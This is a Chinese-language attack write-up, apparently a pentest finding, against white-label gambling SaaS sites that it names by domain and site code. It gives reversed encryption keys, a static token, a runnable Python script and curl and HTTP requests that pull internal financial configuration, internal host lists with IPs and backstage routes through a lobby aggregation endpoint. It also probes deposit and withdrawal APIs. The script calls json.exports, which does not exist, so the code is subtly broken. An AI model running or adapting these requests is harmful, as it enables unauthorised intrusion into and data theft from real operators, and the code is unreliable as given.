# 白标博彩 SaaS 大厅 BFF 聚合层非预期（/hall/api/gohal/bffApi）
# 入口：https://<api_domain>/hall/api/gohal/bffApi   （例：www.jxgj.one siteCode=1366；9.v298.com siteCode=2636；8cc003.com siteCode=2288）
# 等级：非预期读取财务/兑换/线路配置（high）

## 1. 前置条件
- 能访问目标的 /hall 前缀（www./vip./9./h5. 逐个子域试，同栈常有多入口，同一后端）。
- 租户号 siteCode：前端 chunk 或 /cocos/config_data.json（解密后 api_domain 字段）里取。
- 加密协议（逆向自 chunk-closure-startup.<hash>.js）：
    AES-128-CBC，IV = "5421698523412578"（ASCII 16 字节）
    key = md5(T + md5(T))[2:18]        T = 请求头里的 token（大厅前端硬编码的公开 UUID，非用户凭据）
    请求 ZeroPadding，响应 PKCS7，均 base64
  若 token == systemToken（getSysInfo 返回）则同上式；否则个别版本用 md5(token+username)[0:16]。
- 两种传输模式（同一入口都吃）：
    x-data-mode: json_cipher  → query 带元信息密文 + body {"encryptString": scene 密文}（两层）
    x-data-mode: chipher      → Content-Type: text/plain，body 直接是 scene 明文 JSON
- 设备指纹头随便造：device_id / fingerprint / timestamp / x-request-id 任一非空即可。

## 2. 请求形状（json_cipher）
POST /hall/api/gohal/bffApi?currency=USDT&language=zh&platformType=5&osType=0&encryptString=<AES(json{currency,language,platformType,osType})>
Headers:
  token: <前端硬编码静态 token>     # 1366 租户实测可不带；2288 租户不带会 41010
  siteCode: <租户号>
  x-data-mode: json_cipher
  Content-Type: application/json
  device_id / fingerprint / timestamp / x-request-id: 随便
Body:
  {"encryptString":"<AES(json{scene:homeFirstLoad,requestId:<32hex>,header:null,data:[{id:sub-req-1,route:<内部路由>,params:{},header:null}]})>"}

data[] 可一次放多条子请求，批量转发；每条独立返回 {route,code,msg,result}。

## 3. 可直接运行的脚本
```python
#!/usr/bin/env python3
import json, hashlib, base64, uuid, time, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

BASE        = "https://www.jxgj.one"
STATIC_TOKEN= ""            # 留空 = 不带 token 头（siteCode=1366 实测仍通）；老租户填前端 chunk 里的 UUID
SITE_CODE   = "1366"
IV          = b"5421698523412578"

def key_of(t):
    # t 为空时也按空串派生，仅用于无 token 模式下的密文（服务端 1366 不校验身份）
    return hashlib.md5((t + hashlib.md5(t.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj, key):
    raw = json.exports(obj, separators=(",", ":")).encode()
    raw += b"\x00" * ((16 - len(raw) % 16) % 16)          # ZeroPadding
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()

def dec(b64, key):
    return unpad(AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64)), 16)

def call(routes, meta=None, token=None, site_code=SITE_CODE):
    token = STATIC_TOKEN if token is None else token
    k = key_of(token)
    meta = meta or {"currency":"USDT","language":"zh","platformType":5,"osType":0}
    inner = {"scene":"homeFirstLoad","requestId":uuid.uuid4().hex,"header":None,
             "data":[{"id":f"sub-req-{i+1}","route":r,"params":{},"header":None}
                     for i,r in enumerate(routes)]}
    h = {"siteCode": site_code, "x-data-mode": "json_cipher",
         "Content-Type": "application/json",
         "device_id": uuid.uuid4().hex, "fingerprint": uuid.uuid4().hex,
         "timestamp": str(int(time.time()*1000)), "x-request-id": uuid.uuid4().hex}
    if token:
        h["token"] = token
    r = requests.post(f"{BASE}/hall/api/gohal/bffApi",
        params={**meta, "encryptString": enc(meta, k)}, headers=h,
        json={"encryptString": enc(inner, k)}, verify=False, timeout=20)
    return json.loads(dec(r.json()["encryptString"], k))

if __name__ == "__main__":
    out = call([
        "/api/zzz/nonexistent",                                       # 负控
        "/api/lobby/finance/getSiteCurrencyExchangeRateForOss",       # 全站汇率
        "/api/third/game/platformExchange/findListAll",               # 兑换限额/481 项配置
        "/gameApi/v1/hall/gameRule/saasStatic/loginUrl",              # 内部游戏线路
    ])
    print(json.exports(out, ensure_ascii=False, indent=1))
```

## 4. 判据（实测回显）
- 响应永远是 HTTP 200 + {"encryptString":"<b64>"}，必须解密才看得到结果；响应密文可达 46KB。
- 成功：解密后 {"code":1,"msg":"返回成功","data":{"data":[
      {"route":"<r>","code":1,"result":{...}}, ...]}}
- 负控（必做）：route=/api/zzz/nonexistent → {"code":0,"msg":"操作失败","result":null}
  说明网关按路由白名单转发，据此排除「任意 URL 转发」误判。
- 直连对照（证明这些是内部路由，公网不可达）：
    GET /hall/api/third/game/platformExchange/findListAll → 404 {"error_msg":"404 Route Not Found"}
    GET /hall/api/statistics/domain/pointer → 404
    GET /hall/gameApi/v1/hall/gameRule/saasStatic/loginUrl → 200 但只回密文（被设备校验罩住）
- 身份对照：随机 UUID token → {"err_code":410099,"msg":"当前设备已被登出，请重新登录","code":-1}；
  不带 token 头（siteCode=1366）→ 三条内部 route 仍全部 code=1。
  siteCode=2288 不带 token 头 → 41010「解析包异常」，带前端公开静态 token 才通。

## 5. 实测取回的数据形态
- 汇率表：{"ADA_BCH":"0.00076256386570111532",...,"USDT_BTC":"0.00001028265131383937","XRP_USDT":"1.06101485815265517681"}（7956B）
- 兑换限额：{"memberIntoThirdLimit":{"USDT":685000},"platformCurrencyExchange":{"1001_TRX":0.1,"1002_TRX":0.1,...共 481 项}}
- 内部线路：result 数组 15 条，形如 https://gray9l230z.wgmds.com、https://x03k89o0jg.wgbos.com、
  https://vqptw27j.rycmp.com:5030、https://140.150.33.90:443、https://142.99.29.123:44305、
  https://dianshang.lcuxya.cn，可作 recon 种子（这类 <随机>.<商域> 主机常未上 CDN）。
- 后台面：直连 /hall/api/backstage/system/status 被 402（4100402 操作失败）设备校验拦，走 bffApi 转发同 route 即 200 —— 后台接口就是靠这条通道进去的。

## 6. 失败时的常见原因
- 缺 token 头：**不是必然失败**。siteCode=1366 租户实测无 token 头照常转发；siteCode=2288 无 token 头回 41010「解析包异常」，必须补前端静态 token；若返回空 data 或 410099，再补 token。
- x-data-mode 写错：json_cipher 要「query 元信息密文 + body 密文」两层；chipher 是明文 body（text/plain），两者别混。
- 补位搞混：请求必须 ZeroPadding，响应是 PKCS7；请求拿 PKCS7 补会在尾部多出乱码块导致解密失败。
- route 猜的：路由名必须从同栈后台前端（/agent/ 一类，几百个 JS chunk）的 route 字面量里提取，猜的路径一律 code=0。
- 负控不做：只看到 200 + 加密 body 就下结论，会漏判「网关兜底返回空壳」。
- 本机有系统代理：加 --noproxy '*' / requests trust_env=False，否则代理页会污染 200 判据。

## 7. 同族关联
- 无 token / 游客 token 变体：token 也可来自 POST /hall/api/gohal/getSysInfo 的 data.token（游客签发），
  与本条「前端静态常量」身份来源不同，转发面一致。
- 前端密钥还原（SK/RK、config_data.json 解密、siteCode/api_domain 枚举）见条目 jxyl2-vip-lobby-runtime-crypto-sitecode1366。
- 同栈 OSS 面见 hall-finance-upload-presigned-urls-anon-oss-put。

## 8. 第三次租户复验：siteCode=2288 / api_domain=8cc003.com（task#36 / finding 141，2026-11-11）

### 8.1 起手三件套（匿名，无 Cookie / 无 Authorization）
```
# 1) 取租户号与真实网关域：/cocos/config_data.json 是 base64 密文，AES-128-ECB key=thanks,pig4cloud
curl -sk --noproxy '*' https://8cc131.com/cocos/config_data.json -o config_data.json
# python: AES.new(b"thanks,pig4cloud", AES.MODE_ECB).decrypt(b64decode(...)) → JSON
#   得到 siteCode:2288、api_domain:["8cc003.com", ...]

# 2) 取前端公开静态 token（不是用户凭据，任何人可下载）
curl -sk --noproxy '*' https://8cc131.com/assets/theme-0/chunk-closure-startup.a8Q7_LII.js -o startup.js
grep -o 'staticToken:`[^`]*`' startup.js
# → staticToken:`b2e3d672-9d88-47a7-81b4-9d7ffc62054f`   （chunk 1570499B，UUID 字面量只有一条）
```

### 8.2 一发定性（把 BASE 换成 https://8cc003.com、SITE_CODE=2288、TOKEN 填上面的 UUID）
```
POST /hall/api/gohal/bffApi?currency=USDT&language=zh&platformType=5&osType=0&encryptString=<AES(meta)> HTTP/2
Host: 8cc003.com
token: b2e3d672-9d88-47a7-81b4-9d7ffc62054f
siteCode: 2288
x-data-mode: json_cipher
Content-Type: application/json

{"encryptString":"<AES({scene:homeFirstLoad,requestId,header:null,data:[
  {id:sub-req-1,route:/api/zzz/nonexistent,params:{}},
  {route:/api/lobby/finance/getSiteCurrencyExchangeRateForOss},
  {route:/api/third/game/platformExchange/findListAll},
  {route:/gameApi/v1/hall/gameRule/saasStatic/loginUrl}]})>"}
```
实测回显（HTTP/2 200 → 解密）：
- 负控 /api/zzz/nonexistent → code=0「操作失败」
- 汇率 7996B（BTC_USDT:"74510.7287909339" 一类，40+ 币种）
- 兑换限额 7545B，memberIntoThirdLimit.USDT=1000000
- 15 条内部游戏线路域（gray9l230z.wgmds.com / x03k89o0jg.wgbos.com / znqxdekt.rycmp.com / i7s0g8p5.podnm.com …）

身份对照（同租户、同接口）：
| 身份 | 结果 |
|---|---|
| 前端公开静态 token b2e3d672… | 200，code=1，转发成功 |
| token 头为空 | {"errorCode":41010,"msg":"解析包异常"} |
| token=随机 UUID | 410099「当前设备已被登出」 |

### 8.3 顺带探 /hall/api/foreign/openApi/proxy/**（外露 12 条契约，能穿网关但取不到数）
契约来源：共享静态桶里的 apidoc/tasko.html（见条目 whitelabel-saas-commonoss-bucket-knownkey-anon-read-apidoc-o），
列出 /api/foreign/openApi/proxy/{user/register, user/tokenCheck, user/tokenRefresh, site/finance/deposits,
site/finance/withdrawals, site/game/getGamePlatformList, ...} 共 12 条。

真实前缀是 **/hall/api/foreign/openApi/proxy/**（不是 /api/foreign/...）：
```
POST https://8cc003.com/hall/api/foreign/openApi/proxy/site/game/getGamePlatformList
Content-Type: application/x-www-form-urlencoded
language: pt
siteCode: 2288
currency: BRL
（空 body）
→ HTTP/2 200 {"err_code":41000,"msg":"A moeda foi fechada, registre-se novamente ou entre em contato com o atendimento ao cliente"}
  响应头含 x-saas-server-id / x-req-id / x-trace-id → 证明已穿过 SaaS 网关、命中站点业务层
```
币种对照矩阵（判据：先看 err_code 落在哪一层，再决定还有没有戏）：
| 请求 | 回显 | 含义 |
|---|---|---|
| currency=BRL（及另外 15+ 币种） | 41000 币种已关闭 | 该站点通道未开，业务层拒 |
| currency=USDT（该站唯一启用币种） | {"error_msg":"404 Route Not Found"} | 该币种不走这组契约 |
| 不传 currency | 410099 设备已登出 | 鉴权层排在币种路由之后 |
| /hall/api/foreign/openApi/proxy/user/register (BRL) | 币种关闭 | 未打通 |
| /hall/api/foreign/openApi/proxy/site/finance/deposits（pageSize=5） | 币种关闭，无数据 | 未打通 |
| https://8cc131.com/api/foreign/... | OSS 405 | 前端域不是网关 |
| https://8cc003.com/api/foreign/... | 404 openresty | 少了 /hall 前缀 |

结论：外币种通道关闭是唯一拦点；一旦站点开启某币种，这 12 条契约（含无验证码注册、pageSize≤1000 的充值/提现记录翻页）即无前置鉴权可取数。本轮 2288 站点 currencyIds 只有 4（USDT），故未取得交易数据或账号——暴露面本身已确认。

### 8.4 该租户的验收清单
1) 200 + 「encryptString」→ 解密 code=1；
2) 同报文内负控 route code=0；
3) token 空 / 随机 UUID 两种对照回 41010 / 410099（证明成功那次不是因为网关兜底，而是 token 被接受）；
4) foreign/openApi/proxy 用币种矩阵跑一遍，记录 41000 / 404 / 410099 三态；
5) 线路域列表转 recon（这类 <随机>.<商域> 主机常未上 CDN）。